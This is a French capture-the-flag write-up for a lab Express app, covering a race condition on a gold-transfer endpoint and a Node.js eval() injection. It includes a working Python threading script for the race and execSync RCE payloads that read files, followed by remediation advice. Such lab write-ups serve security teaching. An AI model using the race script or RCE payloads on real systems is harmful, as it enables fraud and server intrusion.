# Around the World

- **Catégorie :** reverse engineering (logique web / injection)
- **Difficulté :** hard (1997 pts)
- **Cible :** `10.10.0.2` (port `5555`, Node.js **Express**) - ⚠️ l'IP change à chaque redémarrage du docker (vue aussi en `10.10.0.3`)
- **Objectif :** récupérer le `user.txt`
- **Flag :** `EPI{********}`

> Thème Daft Punk (« Around the World », *secret track*, image `ram.jpg` = album *Random
> Access Memories*). Le « secret track » est un **leurre** : la vraie cible est une RCE.

---

## Résumé de la chaîne d'exploitation

```
nmap 10.10.0.2  →  5555/tcp Express "Around The World"
  └─> register + login  →  dashboard : 10 gold, il en faut 10 000 pour le "Premium Account"
        └─> page Give Gold : commentaire dev "please fix the gold spamming issues!"
              └─> /api/givegold : montant negatif bloque, self-transfert bloque
                    └─> RACE CONDITION : N requetes simultanees lisent le meme solde avant debit
                          └─> ~86 transferts gagnants par salve (10 gold chacun) ; compte vide = grille
                                └─> victim + comptes "mules" jetables jusqu'a > 10 000 gold
                                      └─> POST /api/buypremium  →  debloque /premiumfeatures.html
                                            └─> "calculateur" = eval() de l'input utilisateur (RCE Node.js)
                                                  └─> require('child_process').execSync(...)  →  cat user.txt  🏁
```

---

## Techniques utilisées

- Énumération web (`nmap`, lecture des formulaires / commentaires HTML)
- Analyse de **logique métier** (économie de gold, conditions d'achat)
- **Race condition** (TOCTOU) sur un transfert non atomique → duplication de solde
- Exploitation parallèle synchronisée (barrière de threads pour maximiser la fenêtre)
- Comptes **jetables** pour contourner l'épuisement d'un compte source
- **Injection de code Node.js** via `eval()` → RCE (`child_process.execSync`)
- Écriture de payloads RCE **anti-crash** (renvoyer une valeur, code retour shell = 0)

## Outils utilisés

`nmap`, `curl`, `python3` (`requests`, `threading`), navigateur (DevTools)

---

## 0. Reconnaissance

```bash
nmap -sC -sV -p- 10.10.0.2
```

```
5555/tcp open  http    Node.js Express framework
|_http-title: Around The World
```

Un seul service : une **appli web Express**. On s'enregistre (`/create.html` → `POST /api/create` : `username`, `password`, `password2`) et on se connecte (`/api/login`).

---

## 1. Comprendre l'économie du jeu

Une fois loggé (dashboard) : on a **10 gold**. La page **Purchase** vend un *Premium Account*
à **10 000 gold** (« one step closer to listen to the secret track »). La page **Give Gold**
transfère du gold à un autre utilisateur (`POST /api/givegold` : `user`, `amount`) et porte
un indice en clair :

```html
<!-- Note to devs: please fix the gold spamming issues! -->
```

→ la faille est dans **`/api/givegold`**, et il faut atteindre **10 000 gold**.

---

## 2. Pistes fermées (pour la trace)

- **Montant négatif** (`amount=-10000`) : le serveur enrichirait l'expéditeur… mais c'est
  validé → `You must give some gold!` (`amount > 0` imposé).
- **Self-transfert** (`user = soi-même`) : bloqué → `You cannot give gold to yourself.`

Reste le « gold spamming » → **race condition**.

---

## 3. Race condition sur `/api/givegold`

Le transfert n'est **pas atomique** :

```
lire solde_expediteur
if amount <= 0 : erreur
if amount > solde_expediteur : erreur     ← check
solde_expediteur -= amount                ← debit (asynchrone)
solde_destinataire += amount              ← credit
```

En envoyant **N requêtes en parallèle**, elles passent **toutes le check** en lisant le même
solde (10) **avant** que le débit ne s'applique → le destinataire est crédité N fois.

**Mesure :** une salve (1000 requêtes lancées ensemble via `threading.Barrier`) donne
**~86 transferts gagnants** → `+860 gold` au destinataire, et vide le compte source (grillé,
ne peut plus donner). Il faut donc **~12 salves** avec des comptes neufs (**mules jetables**)
pour dépasser 10 000.

Script (adapter l'IP) :

```python
#!/usr/bin/env python3
import requests, threading, re, random, string
BASE, TARGET, N = "http://10.10.0.3:5555", "mathis", 1000

def login(u,p):
    s=requests.Session(); s.post(f"{BASE}/api/login",data={"username":u,"password":p},allow_redirects=False); return s
def new_mule():
    u=''.join(random.choices(string.ascii_lowercase,k=8)); s=requests.Session()
    s.post(f"{BASE}/api/create",data={"username":u,"password":"x","password2":"x"},allow_redirects=False)
    s.post(f"{BASE}/api/login", data={"username":u,"password":"x"},allow_redirects=False); return u,s
def hdr(s): return "; ".join(f"{c.name}={c.value}" for c in s.cookies)
def gold(s):
    m=re.search(r"Gold:\s*(-?\d+)", s.get(f"{BASE}/home.html").text); return int(m.group(1)) if m else None
def burst(cookie):
    bar=threading.Barrier(N)
    def w():
        bar.wait()
        try: requests.post(f"{BASE}/api/givegold",headers={"Cookie":cookie},data={"user":TARGET,"amount":"10"},allow_redirects=False,timeout=15)
        except Exception: pass
    ts=[threading.Thread(target=w) for _ in range(N)]
    for t in ts: t.start()
    for t in ts: t.join()

mathis=login("mathis","mathis"); victim=login("victim","victim")
if (gold(victim) or 0)>0: burst(hdr(victim))
while (gold(mathis) or 0) < 10010:
    u,m=new_mule(); burst(hdr(m)); print(f"+mule {u} -> mathis:", gold(mathis))
print("SOLDE FINAL:", gold(mathis))
```

Résultat : `mathis` passe de 10 à **> 10 000 gold** (le gold est lié au **compte**, pas à la
session → on peut ensuite acheter depuis le navigateur).

---

## 4. Achat du premium & la vraie faille

Navigateur connecté en `mathis` → **Purchase** → **Buy** (`POST /api/buypremium`). Le lien
caché **Premium Features** apparaît (`premiumlink`, jusque-là `display:none`) → `/premiumfeatures.html`.

Surprise : **pas de secret track**, mais un **« calculateur »** avec un champ libre.
- `2+2` → `4` : il **`eval()`** l'entrée.
- `id` → **crash total du service** : `eval("id")` cherche une variable `id` inexistante →
  `ReferenceError` non rattrapée → **le process Node meurt** (et le conteneur peut redémarrer,
  ré-attribuer l'IP et **réinitialiser la base** → il faut refaire la race).

→ C'est une **injection de code Node.js (RCE)**. Il faut envoyer une **expression qui renvoie
une valeur et ne lève jamais d'exception** (sinon re-crash) - d'où le `; true` final (code
retour shell = 0, sinon `execSync` throw).

---

## 5. RCE & flag

Payload dans le calculateur :

```javascript
require('child_process').execSync('id; pwd; ls -la; find / -name "user.txt" 2>/dev/null; echo ---; cat $(find / -name user.txt 2>/dev/null) 2>/dev/null; true').toString()
```

(variante si `require` hors scope : `process.mainModule.require('child_process').execSync('...').toString()`)

Sortie :

```
uid=1000(gm08) gid=1000(gm08) groups=1000(gm08)
/var/www/html
... (.env, migrations, node_modules, server, site ...)
/home/gm08/user.txt
---
EPI{********}
```

> `We are human after all` → Daft Punk, *Harder, Better, Faster, Stronger*.

🏁 **Challenge validé (user).**

---

## Remédiations (bonnes pratiques défensives)

- **Transferts atomiques** : effectuer débit + crédit dans une **transaction** avec verrou
  (`SELECT ... FOR UPDATE`) ou une mise à jour conditionnelle unique
  (`UPDATE ... SET gold = gold - :n WHERE user = :u AND gold >= :n`). Sinon = race condition
  triviale (« gold spamming »).
- **Ne JAMAIS `eval()` une entrée utilisateur** : pour un calculateur, utiliser un parseur
  mathématique sûr (ex. `mathjs` en mode restreint) ou un sandbox strict - jamais `eval`/`Function`.
- **Valider les montants** côté serveur (déjà fait ici pour ≤ 0 et self, mais la logique
  concurrente restait cassée).
- **Rate limiting / anti-abus** sur les endpoints sensibles (`/api/givegold`) pour couper le
  « spamming » de requêtes.
- **Gestion d'erreurs robuste** : une exception dans un handler ne doit pas tuer le process
  (crash = DoS trivial ici). Envelopper, logguer, répondre 500.
- **Principe du moindre privilège** : le service tourne en `gm08` (pas root) - bien ; mais la
  RCE donne quand même accès à `.env` (secrets) et au `user.txt`.
